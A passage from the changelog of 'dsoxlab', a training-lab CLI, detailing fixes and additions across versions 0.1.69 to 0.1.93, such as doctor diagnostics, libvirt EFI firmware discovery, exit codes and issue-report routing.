  Comparing a theoretical ceiling against a measurement proves nothing, and this
  one was the loudest kind of wrong: required, red, on a working install. It sent
  whoever read it hunting for a disk problem that did not exist, and it taught
  them to distrust the one check that is supposed to be trustworthy.

  The figure stays — the worst case does say something true — but it is now
  announced as a ceiling (`up to 65 GB declared, allocated on demand (qcow2)`)
  and it no longer decides the verdict. RAM keeps its own: `MemAvailable` and the
  sum of `ram_mb` are two measurements of the same nature, so they compare.

### Added

- **A pool that is genuinely full is now named at the moment it fails** (issue
  #209). Relaxing the check above would otherwise have removed a safeguard
  without replacing it. libvirt reports `no space left on device` without naming
  either the pool or the gesture; `provision` now recognises it, says that qcow2
  disks grow with use — so a pool that was enough yesterday can run short today —
  and prints the command that shows what is left.

  That command names **the repository's own pool**, read from
  `infra.providers.kvm.storage_pool`, rather than a presumed `default`: a
  suggested command that targets the wrong pool fails in the hands of whoever
  copies it. The same now holds for the `pool not found` explanation.

  This is the rule the whole #172 → #179 batch established, applied the other way
  round: a check that cannot look never concludes green — and a failure that
  cannot be predicted is named where it actually happens.

## [0.1.93] - 2026-09-25

### Fixed

- **`provision --host X` no longer waits for hosts it did not create** (issue
  #246). The template's `hosts` output derives from `var.hosts`, so from **every**
  host declared in `meta.yml`, not from the ones the apply just brought up. The
  CLI read its wait list from there: a targeted run therefore demanded an answer
  from machines it had explicitly been told not to create.

  `provision --host` exited **8** every single time on a repository declaring more
  than one host, which is nearly always. That made the option useless precisely
  where it matters most: you only target to avoid bringing up a whole topology, so
  in an automated context, where the exit code is read.

  The output keeps its meaning — the declared topology with its addresses — and it
  is the CLI, the only one that knows what it targeted, which narrows the wait.
  The closing message now states what was **checked** and out of how many:
  announcing "1 host ready" on a repository declaring three suggested the other
  two had been judged.

  Found while validating #234, where that exit 8 was first taken for a failure of
  the firmware fix.

## [0.1.92] - 2026-09-25

### Fixed

- **`provision` works on libvirt 8, 9 and 10** (issue #234). The template let
  libvirt pick the EFI firmware (`os.firmware = "efi"`). That automatic choice
  does not survive the Terraform provider reading the XML back on libvirt 8:
  `.os.firmware` comes back `null` and the apply fails on "Provider produced
  inconsistent result after apply", a message naming neither the version, nor the
  cause, nor what to do.

  The template now **names** its loader instead of leaving the choice. The path is
  not hardcoded for all that: it is **discovered** through
  `virsh domcapabilities`, because it differs between distributions
  (`/usr/share/OVMF/` on Debian and Ubuntu, `/usr/share/edk2/` on Fedora and
  Arch) and the 2M/4M variants coexist. libvirt knows where its firmwares are,
  version 8 included, as the issue reporter proved by attaching his
  `domcapabilities`.

  The loader chosen is the one **without Secure Boot**: the `.ms.fd` and
  `.secboot.fd` variants enrol Microsoft's keys, which reject kernels not signed
  by them, and cloud images then hang in `/init`. Only the NVRAM **destination**
  is declared, never `nv_ram.source`, which triggers the second bug described in
  the issue.

  If no usable firmware is exposed, `provision` stops and names the package to
  install, rather than letting Terraform fail on a missing variable.

### Changed

- **The libvirt floor drops from 9.0 back to 8.0.** It was set in 0.1.91 because
  the EFI autoselect failed below it. That cause being gone, keeping the floor
  would have punished machines for a defect that no longer exists: a threshold
  that outlives its reason excludes without protecting anything, and becomes a
  debt nobody dares lift.

  All three versions were **provisioned for real**, and the VM had to **answer
  over SSH**, not merely keep Terraform quiet: **8.0** in an Ubuntu 22.04 VM where
  the defect was first reproduced word for word; **9.0** in a Debian 12 VM nobody
  had ever tried; **10.0** on the reference machine with all three hosts of the
  Linux catalogue, each booted in EFI and answering over SSH and sudo. Nothing
  below 8.0 has been tried, and that is the only reason a floor remains.

## [0.1.91] - 2026-09-25

### Added

- **Supported versions are declared, checked and reported** (issue #234). Nothing
  said a libvirt version could be too old. On libvirt 8.0, `provision` fails
  because the automatically selected EFI firmware does not survive the Terraform
  provider reading the XML back, and the error arrives in Terraform's own
  language — "Provider produced inconsistent result after apply" — naming neither
  the version, nor the cause, nor what to do.

  `doctor` now refuses anything below **libvirt 9.0** and says why. The floor is
  **measured**, not picked out of caution: 10.0 provisions, verified by
  provisioning an AlmaLinux 10 VM; 8.0 fails, as reported. 9.x has been tried by
  nobody and is given the benefit of the doubt rather than ruling out Debian 12
  and AlmaLinux 9, which no measurement condemns. The day one of them is measured
  broken, a single number changes.

  A version virsh reports unreadably comes out as **`unknown`**, neither green
  nor red: we do not refuse a machine over output we could not parse, and we do
  not call it good either. `--strict` has its own code for that (10).

- **`doctor` and `support` report the Terraform provider version actually
  pinned**, read from the state's `.terraform.lock.hcl`. The template's `~> 0.9`
  constraint does not tell you: two machines both honouring it may run different
  versions, and it is that one which decides. Understanding issue #234 required
  digging it out by hand from two reports that carried it in neither; a report now
  carries it without anyone having to ask.

  That check never paints red: it is information, not a prerequisite. No floor is
  known for these providers — the reporter and the reference machine had the
  **same** 0.9.9 — so inventing one would refuse machines on a guess.

- **Supported versions are documented** in the trainer guide, in English and in
  French, with the measurement behind each floor.

## [0.1.90] - 2026-09-25

### Fixed

- **`challenge` announced a working directory where nothing is read** (issue
  #237, reported by @teofeo). The "Working directory" line printed
  `<lab>/challenge` **hardcoded**, while the work happens in
  `<lab>/<runtime.workdir>`. A learner followed that line, crossed it with a
  brief saying "reponses/cours.txt", concluded `challenge/reponses/`, and lost
  half an hour on their first lab by following the tool to the letter.

  The defect applied to **every lab of every catalogue**, not just the demo.
  Measured on the demo: the same three files score **0/100** at the catalogue
  root and **100/100** under the workdir. The line was not merely imprecise, it
  pointed at a place nothing reads.

  The path now comes from the contract. A `vm` lab announces nothing at all: its
  work happens on the machine, and `runtime.workdir` is ignored there even though
  it still carries the model's default value. Relying on the field being set
  would therefore have reproduced the defect the other way round, and it is the
  test that showed it.

- **The demo lab's brief finally says where to write**, without hardcoding any
  path. It points at the line the engine prints and keeps relative paths: every
  catalogue declares its own `runtime.workdir`, so a brief spelling out
  `challenge/work` would recreate the defect elsewhere and teach it to authors.

### Added

- **A guard rail checks the demo lab's brief against its own test.** That lab was
  already played to 100/100 on every release by `tests_e2e/test_parcours.py`, and
  #237 still slipped through: that test asks the CLI for the working directory and
  drops the files in the right place. It proves the lab **can be played**, never
  that its brief **leads to playing it**.

  Every file `test_functional.py` reads must now be cited in the brief, in both
  languages, and the brief must hardcode no workdir. Renaming one without the
  other fails the suite.

## [0.1.89] - 2026-09-25

### Fixed

- **`validate-structure` inspected the working directory, and failed labs that
  had a provider in cache** (issue #238). Terraform drops the README of the
  provider it has just downloaded into `challenge/work/.terraform/`, and its
  relative links point at the provider's GitHub tree, absent from the distributed
  archive. Three labs of `terraform-training` failed for that reason alone, with
  no fix possible on the catalogue side.

  The cost went beyond three false positives: the verdict depended on **the order
  of the commands**. Validating after a `run` accused three labs, validating
  after a `clean` cleared them. A check whose output changes depending on whether
  a cache is lying around stops being a check, and it is then the real structural
  defect that goes unnoticed.

  Internal links and language parity therefore only look at author content now:
  the working directory declared by the lab is left out, as is any hidden or
  tooling-cache directory (`.terraform`, `.venv`, `node_modules`, `vendor`),
  wherever it sits. Nothing is lost on the way: a Markdown file copied into the
  workdir comes from `fixtures/`, which is still checked, and it is now checked
  once rather than zero or twice depending on whether a `run` happened.

### Added

- **`runtime.services[].spawns`: containers a service launches itself are finally
  cleaned up** (issue #239). A service handed the Docker socket creates its own
  containers, which dsoxlab never launched and therefore did not know about. They
  survived `clean` as well as the service shutting down, and held on to their
  published ports: three of them were still running after 15 and 23 hours.

  The next creation then failed with "Bind for 0.0.0.0:2201 failed: port is
  already allocated", somewhere nothing surfaced to the lab. The instance existed
  in the API but never reached `running`, the reference solution found nothing,
  and the lab looked broken for no reason. Two cycles were lost to this. Every
  catalogue had to add its own cleanup in `post_start`, and a lab that forgot fell
  straight back into the defect.

  The lab now declares the name fragments involved and the tool takes care of it.
  Two design points, which matter more than the cleanup itself:

  - spawned containers are removed when dsoxlab **(re)creates** the service
    container and on `clean`, **never** when it reuses a running one. What the
    service has spawned since is then the learner's work in progress, and that is
    exactly what the `post_start` workaround could not tell apart;
  - dsoxlab's own containers (`dsoxlab-…`) are always spared, otherwise an
    over-broad fragment would have one service remove another's container.

  The limit is owned and written into the contract: a name fragment stays a name
  fragment, and two instances of the same product running side by side will step
  on each other. Only a service that labelled its children would allow filtering
  per project, and that does not depend on dsoxlab.

## [0.1.88] - 2026-09-20

### Fixed

- **`doctor` announced terraform and the hypervisor as informational on a
  repository that only provisions** (issue #230). The required/informational
  split derived the need for VMs from the labs alone. A `meta.yml` declaring
  hosts and no `lab.yaml` therefore fell into the "entirely shell catalogue"
  branch, the one that files hypervisors as optional to avoid a discouraging red
  on first run.

  The reasoning still holds for `terraform-training`, which has no `infra:`
  block. It was wrong as soon as hosts are declared, that is on the very
  repository whose main command depends on terraform and libvirt, and
  `doctor --strict` returned **0** there on an environment unable to bring
  anything up. A declared host is a commitment: it will be provisioned.

- **"0 labs" is no longer a failure when the repository declares
  infrastructure.** A stack of throwaway VMs has no reason to carry an exercise,
  and that red was the only one its user ever saw.

### Changed

- **`repo.category` is optional** (issue #231). The field is purely pedagogical:
  it only gives a lab its default `section`. A repository that just provisions
  infrastructure still had to invent a value nothing reads, and that was the one
  blocking friction of this use. `repo.id` remains the only required field.

  The check did not disappear, it moved to where the question "does this
  repository carry labs" can be answered: `validate-structure` asks for
  `repo.category` as soon as one `lab.yaml` exists, and says why, since a lab
  with no `section` of its own inherits an empty one and stays out of reach of
  `list-labs --section`. The parser itself stays tolerant, which is a v1
  guarantee.

### Added

- **`docs/infra-only.md` and its French counterpart**: using dsoxlab as a
  provisioner of throwaway VMs, without writing a single exercise. The whole
  file, which commands apply and which have no object, where the state lives,
  and the three known limits, including this one: **containers are not available
  this way**, since `runtime.services` is declared per lab.

## [0.1.87] - 2026-09-17

### Fixed

- **`support --issue` no longer sends a catalogue's report to the engine just
  because no lab has run yet** (issue #228). Until 0.1.86 the active lab decided
  the destination. Standing at the root of a catalogue, with a section set and
  `repo.issues_url` declared, the issue still went to the engine as long as no
  lab had been started.

  That is precisely the situation of someone whose `run` has just failed, or who
  cannot provision: the report left for the engine while the cause could well be
  a lab's `setup.yaml`. It also made the catalogues' own acceptance criterion
  unverifiable, since `use <section>` followed by `support --issue` could not
  reach the catalogue on three of the four.

  The rule now fits in one sentence, which is what makes it holdable: **write to
  the catalogue whenever there is one at hand and its address is known, to the
  engine otherwise.** It does not distinguish by where the address came from
  (`repo.issues_url` or the `origin` remote): two rules where one suffices would
  be two rules to explain, and `--engine` remains the way out for anyone who
  knows their defect belongs to the tool. A catalogue that is identifiable but
  has no reachable address falls back to the engine rather than failing, since
  losing the report would be worse; an explicit `--catalog` still says so
  instead of quietly switching.

## [0.1.86] - 2026-09-17

### Added

- **`dsoxlab support --issue` opens the issue in the repository that should
  receive it** (issue #225). `support` stopped one step short: it produced an
  anonymised report "ready to paste", then left you to find the repository, the
  template and the right field. That last step is where reports were lost, and
  it happened just when the learner was already stuck on something else.

  Routing is the real gain. A wrong brief, a test that does not prove the state
  of the system, a dead `doc_url` are **catalogue** defects, not engine ones;
  they still landed on the tool's repository for want of anywhere else to go,
  and had to be transferred by hand afterwards. The CLI is the only one that can
  tell without guessing: an active lab sends the issue to the catalogue, its
  absence to the engine, and `--engine` / `--catalog` force the choice.

  The **shape** is detected on disk, never assumed. An issue form ignores
  `body=` and is filled field by field: a command written against `body` would
  have looked like it worked while opening nothing but an empty form, with
  nothing in the output to say so. dsoxlab therefore reads the
  `.github/ISSUE_TEMPLATE/` of the target repository and fills the identifiers
  it recognises (`lab`, `support`, `os`, `runtime`, `reproduce`), by exact
  match. None is guessed from a label, and a repository without a form gets a
  Markdown body instead.

  **Length** is handled, not hoped for. Percent-encoding triples every byte, and
  an over-long URL does not open: it returns a 414. The report is therefore cut
  back in three steps, whole, then without its log lines, then bare form, and
  the message says which of the three applies.

  Nothing is sent without confirmation, `--yes` skips it for scripted use, and
  `--print` returns the URL without opening a browser, like `guide --print`.

- **`meta.yml: repo.issues_url`**, an optional contract field. It declares where
  to file an issue about that catalogue. Without it the tool falls back to the
  repository's `origin` remote, which works on all four current catalogues but
  assumes a remote by that name and a host whose issues live under
  `<repo>/issues`. Declaring it removes the assumption. **No catalogue address is
  written in `src/dsoxlab/`**, and a token that an HTTPS clone may carry in clear
  inside its remote is stripped before anything is displayed.

### Fixed

- **`dsoxlab support --log-lines 0` attached the whole log**, the exact opposite
  of what its help has always promised ("0 to include none"). `lines[-0:]` is
  `lines[0:]` in Python, so the slice meant to take nothing took everything. The
  defect stayed invisible as long as nobody asked for zero lines; it surfaced the
  day report length started deciding something.

## [0.1.85] - 2026-08-24

### Fixed

- **The author guide no longer describes a trap that 0.1.84 removed** (issue
  #195). `docs/catalog-author.md` still announced that an undeclared fixture
  passed silently — « nothing says so » — twelve versions after the check that
  reports it was added. The page now states what actually happens, in both
  directions and with the exit code.

### Added

- **A test keeps the author guide in step with the validators.** Every anomaly
  key a validator can emit must be cited in `docs/catalog-author.*`, and no key
  may be cited that no longer exists. Adding a check without documenting it
  fails the suite, and the message names the missing key.

  Correcting a stale sentence protects nothing — it goes stale again. What was
  missing is anything mechanical tying *what the validator detects* to *what the
  documentation says about it*. The guard cannot read a sentence, but it forces
  the page open at the moment the behaviour changes, which is the moment that
  was missed.

  The pages gained the table this required: all 25 keys an author can act on,
  with what each one means. Three keys are exempt by name — they depend on the
  network or on a file incident, not on the contract an author writes.


## [0.1.84] - 2026-08-24

This release closes the blind-spot audit. Its entries were developed as
0.1.73 through 0.1.83, merged the same day and published here in one go —
those numbers were never tagged, so nothing was ever installable under
them.

### Added

- **`doctor` now checks the three prerequisites that decide whether a `vm` lab
  can run at all** (issue #169). `virsh version` answers perfectly on a machine
  with no hardware virtualization: the diagnosis was fully green while
  `provision` failed in Terraform language ("could not find capabilities for
  domaintype=kvm"), or crawled off into software emulation until everything
  timed out. Three new checks, each with a stable key in `doctor --json`:

  - `hw_virt` reads `/dev/kvm` where qemu will look for it. Absent means the vm
    labs cannot run on this machine, and the detail says where the gesture
    belongs: the BIOS, or nested virtualization in the host hypervisor, machine
    powered off. Present but not openable is a different state with an
    executable fix (`usermod -aG kvm`, `needs_relogin`).
  - `cpu_arch` confronts `platform.machine()` with the images the active
    provider can furnish: the kvm template only packages x86_64 images, and on
    aarch64 nothing will ever boot. The mismatch names both sides.
  - `resources` compares `MemAvailable` and the libvirt pool's free space to
    the sum of `ram_mb` and `disk_gb` (+ `extra_disk_gb`) the catalog's
    `meta.yml` declares. A field report gave the scale: a provisioning already
    expired on a 2 vCPU / 4 GB host, ready at 181 seconds for a 180 timeout.

  All three are required only when the catalog declares `vm` labs on a local
  hypervisor: a 100 % `shell` catalog (terraform-training) shows none of them,
  and a remote provider measures nothing on this machine.

- **A probe that cannot measure no longer concludes anything: `state: unknown`**.
  An unreadable `/proc/meminfo` or a silent libvirt pool is neither the
  reassuring green of an unearned "ok" nor the accusing red of an unproven
  failure. The token is exposed by `doctor --json` and rendered as "? not
  measured"; it never paints the top-level verdict red.

- **`validate-structure` now compares `fixtures/` against the declaration**,
  both ways: declared-but-missing, present-but-undeclared, and a path escaping
  the workdir. The check runs in the default (offline) set, so a catalogue's CI
  catches the mistake before a learner does. Hidden files are exempt: a
  `.gitkeep` versions an empty directory, and flagging it would be a false
  positive every author would learn to ignore.

- **`git` and `docker` are `doctor` checks.** Neither is a Python dependency —
  `uv tool install` brings neither — and neither was declared anywhere. `git`
  is required everywhere, since `catalog add` clones. `docker` follows what the
  catalogue declares: required as soon as one lab declares `runtime.services`,
  informational otherwise, so a repository that does not use it never sees red
  for it.
- **`CommandResult.failure`** names *why* a command could not run
  (`not_found`, `timeout`, `os_error`), separately from a non-zero return code.
  The two call for opposite gestures — read stderr, versus install a package or
  retry — and a caller reading only `returncode` conflated them.

- **`doctor --strict` turns the diagnosis into an exit code** (issue #176).
  `doctor` exited 0 whatever the state of its checks, which is the right call
  for a human — a diagnosis is not a failure — but made the command unusable as
  an automated gate: a script had to parse the JSON to learn whether anything
  was missing.

  Two codes rather than one, because the two situations call for different
  gestures:

  | Mode | Code | When |
  | --- | --- | --- |
  | `doctor` | `0` | always, unchanged |
  | `doctor --strict` | `9` | a required check failed |
  | `doctor --strict` | `10` | a required check could not be measured |

  `9` gets repaired, `10` gets measured again. An environment whose probe did
  not complete is not validated for all that — which is exactly what an image
  build must not mistake for a success. `9` wins when both coexist: a certainty
  outweighs an ignorance.

  The default does not move, and `--strict` changes nothing else: the table and
  the document are still rendered, **before** the code lands, so a caller
  receiving a non-zero code can still read what went wrong.

- **CI validates the three packaged Terraform templates** (issue #175). The
  pipeline covered lint, mypy, unit tests, fuzzing and an e2e suite on the
  installed wheel — but ran **no `terraform validate` anywhere**, no
  provisioning, and its e2e suite only plays the demo lab, which is `shell`.
  The templates are pinned to `~> 0.9` (kvm) and `~> 0.3` (incus): a minor
  provider release can break the schema, and this repository has already lived
  through it. The existing unit tests on those templates assert that a file
  contains a string, not that Terraform can read it, so a template regression
  was only ever discovered on a learner's machine, in Terraform's own language.

  The job runs `terraform init -backend=false` then `terraform validate` on
  kvm, incus and outscale, collects every failure rather than stopping at the
  first, names the offending provider through `::error::`, and fails the build.
  Terraform comes from the vendor's release archive with its published
  checksum, following the pattern already used for poutine — no third-party
  action is added to the supply chain.

- **`doctor` gains an `egress` check.** Provisioning downloads an image, then
  cloud-init installs packages: without outbound access both fail. The mirrors
  it probes are **read from the packaged templates**, never written into the
  engine, and a single reachable mirror is enough to conclude — what is at
  stake is outbound access itself, not one mirror's availability. Required on a
  repository that provisions VMs, informational otherwise.

- **`doctor` now checks the Incus storage pool**
  (linux-dsoxlab-training#54). A user reported that on a failed Incus
  provisioning, "only the KVM-related fixes are offered". The symptom was right
  and the obvious hypothesis wrong: `_check_incus` *does* offer `incus admin
  init` — but only when `incus list` fails saying so. `incus list` **succeeds**
  on a never-initialised install: it simply returns an empty list. The check
  passed green, and the Incus branch of `doctor` only added the ISO tool, where
  the KVM branch has checked its storage pool for a long time. The template
  creates the network but hard-codes `pool = "default"` without creating it.

### Changed

- **A fixture that cannot be copied now fails `run` instead of being skipped.**
  This reverses an earlier decision — that a typo in one entry should not
  deprive the learner of the whole workdir. It is the missing file that
  deprives them: an authoring mistake is not something they can fix, and an
  amputated exercise fails `check` for reasons they will look for in their own
  work. Validation happens before any copy, so it is all or nothing: a
  half-filled workdir looks like it works. Every offending fixture is named at
  once, so an author fixes them in one pass rather than one `run` per fixture.

- **Pulling an image is now separate from starting a container.** The first
  `docker run` pulled the image within its own 180-second budget: beyond that
  the command failed on a startup message that never mentioned the network, and
  below it `run` hung for minutes without saying why. The pull now has its own
  budget and announces itself, and is skipped when the image is already local.

- **The log now speaks one language, and it is English** (issue #140). It mixed
  French and English, which is not a matter of taste: this is the file
  `dsoxlab support` collects and that a user pastes into a bug report. Measured
  before being fixed — **41 French messages against 4 English ones**.

  `logger.*` calls stay **deliberately outside** the i18n guard: a log line is
  not interface text, it never goes through `_()`, and translating it at
  runtime would make two bug reports incomparable depending on the locale of
  whoever produced them. That exclusion justified not *translating* the log,
  not leaving it incoherent.

  English wins for three reasons: a log line gets searched **word for word**,
  it gets compared between machines with different locales, and it is read by
  someone diagnosing — next to the output of terraform, ansible and virsh,
  which is already English.

  The rule is written where a contributor meets it (the PR template) and held
  by `test_journal_en_anglais.py`. Without a test it would come undone line by
  line, which is exactly what happened to the interface before its own guard
  existed.

### Fixed

- **`provision` announced success after giving up on hosts that never answered**
  (issue #170). A timeout was a mere warning; the command then printed
  "✔ N hosts provisioned" and exited 0. The infrastructure existed but was not
  usable, and the next `run` failed with "unreachable" without any visible link
  to the cause. Every script testing the return code was blind — including the
  build of a ready-made image, which will rely on it. A dedicated exit code
  (`8`) now says it, alongside the ones for orphans.

- **`check --json` was polluted as soon as a lab declared services** (issue
  #171). `_valider` did not propagate `quiet` to `_ensure_services`, whose
  progress messages went to stdout: `dsoxlab check --json | jq` failed on any
  such lab. This was the defect fixed in 0.1.23, back through a side door.

  `quiet` silences **progress only**. Errors keep going to stderr in both modes:
  a service refusing to start must still be heard, or `--json` would hide the
  one thing that matters.

- **The libvirt pool check concluded "green" when it could not look** (issue
  #172). The probe invoked `virsh -c qemu:///system` directly, without the
  `sudo -n` prefix detection that `infra/libvirt.py` was built for: on any
  machine where the system URI requires privileges, the probe failed every
  time, and that failure was reported as `ok` — a permanently green check
  right where `provision` was about to die on "Pool Not Found". The probe now
  goes through `run_virsh`, and a probe that cannot measure yields
  `state: unknown` (introduced in 0.1.73), which never paints the verdict
  green nor red. `_check_kvm` also queries the **system URI** explicitly: a
  bare `virsh version` may target the session URI depending on the
  distribution, and answer perfectly for a user the system URI refuses.

- **Three raw `sudo virsh` calls without `-n` could hang or fail silently**
  (issue #173). `_ensure_kvm_dhcp_leases` (twice) and `_reset_kvm_domain`
  captured their output, so a sudo password prompt had no terminal to show on
  and the call hung; on a machine configured through the `libvirt` group
  without sudo rights, the DHCP lease was never planted and the failure went
  to a log nobody reads, the host later dying as "unreachable" with no visible
  cause. All three calls now go through `run_virsh` (detected path, system
  URI, never a prompt), and a refused lease is printed **on screen** by
  `provision`, not just logged. A guard test now rejects any
  `subprocess.run(["sudo", …])` that captures its output without `-n` in
  `src/dsoxlab/`, on the model of the anti-`shell=True` guard from 0.1.70.

- `run_command` now converts every `OSError` into a `CommandError` instead of
  letting a binary that vanishes mid-run crash the caller — a diagnosis must
  not die while diagnosing.

- **A fixture that cannot be copied no longer leaves an empty work directory in
  silence** (issue #177). `ShellRuntime` iterates over `runtime.fixtures`, not
  over the contents of `fixtures/`, so both possible gaps caused the same
  damage without a word: a fixture *declared but missing from disk* went to a
  `logger.warning`, and a fixture *present but undeclared* was never read. In
  both cases `dsoxlab run` created an empty `challenge/work`, exited **0**, and
  the learner had nothing to do. This is the defect that made **7 labs of
  `terraform-training` unplayable on 2026-07-28**, all marked done — and it hid
  all the better because the tooling that checks the solutions copies the whole
  directory, so the answer key went green while the learner's path was broken.

- **`run_command(check=False)` now keeps its promise** (issue #174). A missing
  binary, an expired timeout or any other `OSError` raised a `CommandError`
  *whatever the options*, so any caller expecting a `CommandResult` in all
  circumstances was wrong — and the parameter name encouraged them to expect
  it. Two victims, measured by running them before being fixed: `dsoxlab
  catalog add` exited with a Python traceback on a machine without git, which
  is the second command of the onboarding path; and a probe that timed out
  aborted the **whole** retry loop instead of counting as one failure to retry.
- **A missing i18n key no longer reaches the user as a raw key.** `_()` returns
  the key itself when it is undefined, so a key added to the code but not to
  the dictionaries printed as `catalog_git_absent`. A guard existed but stopped
  at `validators/` and `models/`; it now covers every literal `_("…")` in the
  package, in both languages.

- **A lab whose container engine is unreachable no longer shows as ready**
  (issue #179). `_services_degrades` returned an empty list when
  `docker_available()` was false, so "Docker **was** there and its daemon went
  down" was indistinguishable from "Docker was never installed". In the first
  case the lab really is unplayable — `run` already fails on it explicitly with
  exit code 2 — yet `status` announced `ready`, or even `validated` when a score
  existed from an earlier session.
- The two causes are now told apart, because they call for opposite gestures:
  install a package, versus start a daemon and check the account may talk to it.
  A lab that declares **no** service still ignores the engine entirely, without
  even paying for a probe — that was the sound half of the original decision,
  and it is kept and tested on its own.

- **A cloud-init that finished badly now says so** (issue #178).
  `wait_for_hosts_ready` ran `cloud-init status --wait >/dev/null 2>&1 || true`:
  both the state *and* the return code went to the bin. Offline, behind a proxy
  or on a slow mirror, the fifteen first-boot packages do not install,
  cloud-init ends up `degraded`, and the host was **still declared ready** —
  labs then failed on missing commands with nothing linking the two. Not
  blocking remains the right call: what matters to hand back control is that
  cloud-init has *finished*. But finishing badly must be said.

- **A real-container test can no longer start without a readiness probe**
  (issue #155). Two tests of `test_services.py` failed intermittently, always
  under load, never at rest. Their common trait: they waited for a **real**
  container. Without a probe, `start` hands back control as soon as `docker
  run` answers, which says nothing about the service inside — the next step
  becomes a race, won at rest and lost under load.

  The instability itself no longer reproduces: measured under sustained Docker
  load, 12 targeted runs and 4 full suites, not one failure. What this adds is
  a guard against the **regression** of the fix, with exemptions named one by
  one and motivated — a test whose container dies on purpose cannot carry a
  probe, and requiring one would turn the guard into an obstacle.

- **`test_post_start_en_echec_reel_leve_service_error` was passing for the
  wrong reason.** Without a probe, the `ServiceError` it expects could come
  from the container not yet accepting a `docker exec`, rather than from the
  failing command it means to prove. It now declares a probe and asserts that
  the error names the offending command.

### Documentation

- **The upstream-image decision is now written down**, in
  `templates/terraform/README.md`. The seven image URLs point at mutable
  `latest` / `current` paths, and that is a choice: pinning a checksum that
  nobody keeps current would serve learners an increasingly stale image, with
  its known vulnerabilities — the hardening would become the vector of the
  problem it claims to address. The reasons it is acceptable here, and the
  conditions that would reverse it, are spelled out.

- **The first-boot package decision is written down**, in
  `templates/cloud-init/README.md`. Blocking on a `degraded` was rejected —
  cloud-init reports a global state, so it would treat a missing `tree` like a
  missing `lvm2`. Pre-baked images are the real answer but a project of their
  own. Per-lab package declarations would change the frozen v1 contract. What
  was retained is making the failure visible at the three moments that matter:
  before, during, and in the message that names the host.

## [0.1.72] - 2026-08-24

### Fixed

- **An execution that measured nothing was recorded as 0/100, and the lab turned
  "validated"** (issue #168). When pytest cannot collect — a `conftest.py` that
  raises on import, an unreachable machine, a missing dependency — the result
  carries `total == 0`. `compute_score` already refused to guess a score there,
  but that refusal stopped short of the database.

  The cascade did the damage, and every link was correct on its own:
  `get_best_scores` saw the lab because it had a row; `status` reported
  `validated` because a score existed; `next` skipped it because "a graded lab,
  even at 0, is no longer the next step". The learner believed they had failed
  an exercise **they never got to play**, and the path moved on without them.

  Nothing is recorded now when nothing was measured, `check` says so instead of
  showing a 0, and `check --json` carries `recorded` so an integration can tell a
  real failure from an environment that never ran. The predicate lives in **one
  place**, read by both the recorder and the machine output, so it cannot drift.


## [0.1.71] - 2026-08-24

### Added

- **`dsoxlab new catalog` and `dsoxlab new lab`: a skeleton that already matches
  the contract** (issue #88). Writing a catalog meant knowing the contract by
  heart, or copying an existing repository. Both paths produce the same
  mistakes — a missing required file, a test file whose name is not the one the
  validator expects, a fixture shipped but never declared — and the penalty is
  silent: a `lab.yaml` that raises while parsing is never examined by
  `validate-structure`, so a beginner ends up with a catalog that "passes
  validation" and shows no lab at all.

  ```console
  $ dsoxlab new catalog my-catalog
  $ cd my-catalog && dsoxlab new lab first-lab --runtime shell
  $ dsoxlab list-labs && dsoxlab validate-structure
  ```

  The skeleton differs by runtime, as the contract demands: a `shell` lab
  declares its `workdir`, a `vm` lab its `targets` and both playbooks.

  **The generated test fails**, and is not skipped. A skeleton green from the
  start would teach the wrong habit — grading without checking anything — and a
  skipped test says neither that the work remains nor that it is done. A failing
  test says the first, which is what its author needs.

  The generated skeleton is checked against the **published schemas**, not only
  against `validate-structure`: the contract is frozen and its schemas are
  published, so ignoring them would let the generator drift into a variant
  without anything saying so. That check caught the first version of this
  generator, which wrote an unquoted `:` inside a description — valid-looking
  YAML that would not load, and a lab that vanished in silence.

## [0.1.70] - 2026-08-24

### Changed

- **`doctor --fix` no longer runs shell strings: a typed, categorized fix.**
  (#89) The most intrusive command of the tool — often under sudo — was also
  the only one executing strings through a shell (`subprocess.run(...,
  shell=True)`, the single occurrence in `src/dsoxlab/`). Remediations are now
  a typed `Fix`: a sequence of argv played **in order, token by token, without
  any shell**, through the central `run_command` wrapper. An argument carrying
  a space reaches the command whole, which is precisely what a shell string
  would have split — and what a new test proves.

  Each fix also carries a category, and the category drives the message:
  `automatic` (run, effect immediate), `manual` (**never** run: `--fix` names
  the step, the human takes it), `needs_relogin` and `needs_reboot` (run, then
  `doctor` says the line will stay red until the session or the machine
  restarts — a delayed effect, not a failure). Before that, a successful
  `usermod -aG` looked exactly like a failed one: the user re-ran `doctor`,
  saw the same red line, and concluded the fix had not worked.

  `doctor --json` now exposes `fix_kind` on each check, and `fix` becomes the
  readable form of the typed commands (documented in `docs/machine-output.md`).

### Fixed

- **Nothing said that a merged version had never been tagged.** It happened
  twice on 2026-08-24: 0.1.64, then 0.1.68, were merged into main, described in
  the CHANGELOG, and never tagged. PyPI stayed one version behind while the
  repository had moved on. The existing checks all ask whether the *next* tag
  can be pushed; none asked whether the previous one ever was. A skipped version
  does not come back: the next one takes its place, and what the first announced
  never reaches anyone.

  `check-release.py` now verifies that **every version described in the
  CHANGELOG is served by the PyPI index**, the current one excepted. It checks
  the index rather than git tags because that is the question that matters:
  0.1.26 is installable although no tag carries it, having shipped under the
  0.1.25 tag. That exemption is named and motivated in the script, as the
  absent-paths list of `generer-doc.py` already does.

  A second test came out of testing the first: removing a check from `main()`'s
  sequence made no test fail, since they all call the functions directly. A
  check that exists but nobody calls guards nothing — one test now asserts the
  eight of them are actually wired.


## [0.1.69] - 2026-08-24

### Changed

- **`cli.py` becomes a package, split by audience** (issue #119). It had grown
  from entry point to catch-all: **3 289 lines** and 34 commands, though the
  business logic lives elsewhere. Not a design flaw but a trajectory one, each
  new command adding its options, validation and orchestration. `catalog`,
  `infra` and `status`, all landed today, made it hard to postpone further.

  Fourteen modules now, none above 400 lines except one (see below):
  `contexte`, `parcours`, `indices`, `progression` for the learner;
  `infrastructure`, `destruction`, `etat`; `catalogues`; `auteur`,
  `instructeur`, `diagnostic`; plus `_socle`, `_commun` and `_barres` for what
  they share.

  **Nothing moves for anyone outside.** `dsoxlab.cli:main` is still the declared
  entry point and `from dsoxlab.cli import app` still works. Above all,
  `dsoxlab --help` lists the same commands **in the same order**: Typer displays
  them in registration order, so splitting reordered them silently. That order
  is now an explicit, tested decision rather than a consequence of where someone
  pasted a decorator.

  The split also revealed that three progress-bar helpers — used by `provision`
  and `run` — had ended up glued after `destroy`, which is why that block
  measured 435 lines. They now have their own module.

  `_commun.py` is itself split in three, by the moment each helper acts:
  resolving a command's context stays in `_commun`, `_amorcage` holds what wraps
  every invocation (the global callback, the version, the update notice), and
